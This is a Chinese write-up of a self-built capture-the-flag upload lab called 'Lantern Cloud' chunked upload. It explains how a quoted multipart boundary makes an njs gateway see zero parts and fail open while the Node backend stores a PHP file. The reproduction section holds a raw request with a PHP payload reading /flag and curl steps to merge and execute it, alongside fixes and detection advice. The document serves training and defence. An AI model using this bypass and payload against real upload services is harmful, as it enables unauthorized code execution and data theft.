# 第 13 关 · Lantern Cloud 大文件分片

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | Nginx 1.31.8 + njs 0.9.9（站点网关）/ Node.js 22（上传服务）/ PHP 8.3.35 + Apache（交付站点） |
| 镜像 | `upload-labs-next/lantern-13:1`、`nginx:alpine`、`upload-labs-next/lantern-edge:1` |
| 端口 | 入口 `127.0.0.1:8113 → 80`（Nginx）；交付站点 `127.0.0.1:9113 → 80`；上传服务仅容器网络 `8080` |
| 测试端口 | `LAB_PORT=18113`、`LAB_EDGE_PORT=19113` |
| flag | 交付站点容器 `/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/13-chunked-upload/checks/solve.sh`，37 项断言全部通过 |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18113 LAB_EDGE_PORT=19113 \
  docker compose -f systems/lantern-cloud/levels/13-chunked-upload/docker/docker-compose.yaml up -d --build
# 浏览器访问 http://127.0.0.1:18113/
docker compose -f systems/lantern-cloud/levels/13-chunked-upload/docker/docker-compose.yaml down -v
```

三个服务：`lantern-13-gate`（Nginx + njs，唯一对外入口）、`lantern-13-app`（Node 上传服务，仅 `expose`）、`lantern-13-edge`（PHP 8.3/Apache 交付站点，与上传服务共享命名卷 `sites`）。Nginx 配置 `client_body_buffer_size 8m`，保证 1 MB 分片在 `js_content` 阶段能以 `r.requestBuffer` 读取；`error_log /dev/stderr info` 输出网关日志。app 带健康检查，Nginx 等其就绪后启动。

```bash
LAB_PORT=18113 LAB_EDGE_PORT=19113 bash systems/lantern-cloud/levels/13-chunked-upload/checks/solve.sh
# 结果：37 项通过，0 项失败
```

## 3. 业务链路

1. `GET /` 创建分片任务：文件名 + 分片数（1–20），生成 `t-1`…。
2. 任务页展示进度条、分片表（块号、文件名、大小、ETag、时间）与「合并并发布」按钮；浏览器 JS 按 1 MB 切片依次上传。
3. `POST /api/tasks/<id>/chunks/<n>` 经 Nginx `location ~ ^/api/tasks/[^/]+/chunks/[^/]+$` 进入 njs 网关。网关按 `Content-Type` 的 boundary 切分部件、检查文件名，放行后通过子请求转发给上传服务；上传服务再用标准 multipart 解析入库。
4. `POST /api/tasks/<id>/merge` 按块号顺序拼接；合并名取第 1 片的文件名；写入共享卷并发布到交付站点。
5. `GET /download/<id>/<name>` 以 attachment 返回原始字节，不执行。

正常玩家路径：创建 2 片任务 → 上传两片 → 合并 → 在交付站点打开文本文件；重传某片会更新 ETag，重新合并后内容更新。

## 4. 相关源码

- 网关解析：`systems/lantern-cloud/levels/13-chunked-upload/nginx/gate.js:4` `boundaryOf()`，`gate.js:9` `splitParts()`，`gate.js:26` `handle()`。
  - `gate.js:42` 输出 `gate bytes=… boundary=… parts=… names=… decision=…`。
  - 转发：`gate.js:47` `r.subrequest('/internal' + r.uri, …)`，带 `X-Gate-Parts`。
- Nginx 配置：`levels/13-chunked-upload/nginx/nginx.conf`
  - `location ~ ^/api/tasks/[^/]+/chunks/[^/]+$ { js_content gate.handle; }`
  - `location /internal/ { internal; proxy_pass http://lantern-13-app:8080/; }`
- 上传服务解析：`levels/13-chunked-upload/src/server.js:57` `boundaryOf()`（支持引号 boundary），`server.js:62` `rawParts()`。
- 分片入库：`server.js:284` 路由与 `server.js:301` 日志 `[ingest] gate-chunks=… boundary=… parts=… name=…`。
- 合并：`server.js:237` `mergeTask()`，按块号读取、以第 0 片文件名落盘。
- 交付站点镜像：`systems/lantern-cloud/edge/Dockerfile`。

## 5. 根因

同一份 `Content-Type` 的 boundary 被两侧按不同语法解读：

- 网关 `gate.js:4` 的正则 `boundary=([^;]+)` 把引号当成 boundary 的一部分。对 `boundary="----a b"; charset=utf-8`，网关得到 `"----a b"`，用 `--"----a b"` 去切分原始 body，切出 **0 个部件**；没有部件就没有文件名可检查，网关按「无文件」放行。
- 上传服务 `server.js:57` 按 RFC 2046 处理带引号的 boundary，得到 `----a b`，切出 **1 个部件**，文件名 `probe.php`，直接入库。
- 合并 `server.js:237` 信任首片文件名，未再检查扩展名；共享卷目录由 PHP 站点直接提供。

一句话：`gate.js:4` 对引号 boundary 的朴素切分与 `server.js:57` 的标准解析不一致，网关在 0 部件时 fail-open，而 `mergeTask()` 不再复核首片名，最终把脚本合并进可执行站点目录。

## 6. 复现步骤

**正常两片合并**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -d 'filename=manual.txt&total=2' \
  http://127.0.0.1:18113/api/tasks
# http://127.0.0.1:18113/tasks/t-1
printf 'AAAA' > p0; printf 'BBBB' > p1
curl -sS -F 'chunk=@p0;type=text/plain;filename=manual.txt' \
  http://127.0.0.1:18113/api/tasks/t-1/chunks/0
# {"chunk":0,"name":"manual.txt","size":4,"etag":"..."}
curl -sS -F 'chunk=@p1;type=text/plain;filename=manual.txt' \
  http://127.0.0.1:18113/api/tasks/t-1/chunks/1
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18113/api/tasks/t-1/merge
# http://127.0.0.1:18113/tasks/t-1?merged=1
curl -sS http://127.0.0.1:19113/t-1/manual.txt
# AAAABBBB
```

**反例：普通 boundary + 脚本名**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F 'chunk=@probe.php;type=application/octet-stream;filename=probe.php' \
  http://127.0.0.1:18113/api/tasks/t-2/chunks/0
# 403
```

**预期链：引号 boundary + chunked**

原始 socket 发送（测试里的 `python3` 片段），关键请求头与部件：

```
POST /api/tasks/t-3/chunks/0 HTTP/1.1
Content-Type: multipart/form-data; boundary="----a b"; charset=utf-8
Transfer-Encoding: chunked

------a b
Content-Disposition: form-data; name="chunk"; filename="probe.php"
Content-Type: application/octet-stream

<?php echo file_get_contents('/flag'); ?>
------a b--
```

body 按 17 字节切片以 chunked 帧发送。响应 200，JSON 含 `"name":"probe.php"`。

**两侧日志**

```
gate: gate bytes=141 boundary="----a b" parts=0 names= decision=allow
app:  [ingest] gate-chunks=0 boundary=----a b parts=1 names=probe.php chunk=0 name=probe.php
```

**合并并访问**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18113/api/tasks/t-3/merge
curl -sS http://127.0.0.1:19113/t-3/probe.php
# flag{...}
```

**对照：原始下载不执行**

```bash
curl -sS http://127.0.0.1:18113/download/t-3/probe.php
# <?php echo file_get_contents('/flag'); ?>
```

## 7. flag 获取与验证

测试实测：

```
  ok   网关按引号原样切分得到 0 个部件
  ok   网关因此放行
  ok   上传服务按标准 boundary 切出 1 个部件
  ok   上传服务记录实际文件名
  ok   恶意首片参与合并
  ok   交付站点执行合并文件并输出目标内容
```

交付站点返回 `<注入的 flag>`（测试注入值）。原始下载断言不含 flag。

## 8. 修复建议

1. 网关解析 boundary 必须按 RFC 2046 处理 quoted-string，并与上传服务使用同一解析库/同一配置；无法解析时应 fail-closed，而不是按 0 部件放行。
2. 网关与上传服务对「部件数、文件名」做一致性校验；`X-Gate-Parts` 只用于日志不够，应作为拒绝依据。
3. 合并不应信任客户端提供的首片文件名；最终名由任务创建时的服务端 ID + 允许扩展名生成，合并前再检查一次。
4. 交付站点根目录禁用 PHP 执行；上传/合并目录与可执行站点目录分离。

## 9. 与真实来源的差异声明

- 本关是**自建机制，无 CVE 锚点**（PLAN 第 13 行即标注「自建」）。它模拟的是「Nginx 侧脚本/网关解析」与「Node multipart 解析」对同一 boundary 的语法差异；不声称对应某个真实产品的漏洞编号。
- 网关是运行在真实 Nginx 1.31.8 中的 njs 0.9.9 脚本（`js_content` + `r.subrequest`），不是伪造成 Nginx 的 Node 中间件；分片 body 通过真实 `Transfer-Encoding: chunked` 发送，Nginx 解码后 `r.requestBuffer` 读到 141 字节，日志可复核。
- njs 的字符串按 UTF-8 解读用于切分；本关只解析头部、不修改转发的原始 Buffer，因此二进制分片不受影响。真实网关若需要解析二进制内容，应使用 Buffer 级扫描；这是实现差异，WP 明确记录。
- boundary 的引号写法在 RFC 2046 中是合法 quoted-string；「畸形」指朴素网关解析器的视角，不是协议层畸形。验收同时覆盖普通 boundary 的正常/拒绝路径。
- 交付站点是真实 PHP 8.3.35/Apache；`nginx:alpine` 为浮动 tag，本次实测版本 nginx/1.31.8、njs 0.9.9（镜像 digest `sha256:fed7e14b…` 记录于施工记录）。界面按 Parse Dashboard 源码布局自建，无真实后台截图。

## 10. 检测与防御视角

- 网关与后端分别记录 boundary 原文、部件数、文件名；两者不一致（尤其网关 0 部件、后端 ≥1 部件）应告警并拒绝。
- 监控 chunked 请求中带引号 boundary 的使用频率；正常浏览器生成的 boundary 不带引号，突然出现可作为异常信号。
- 合并动作应审计「最终文件名来源」，对首片文件名与任务创建名不一致的请求告警。
- 站点目录新增脚本扩展名、以及合并后文件被执行，都是可检测的终点信号。
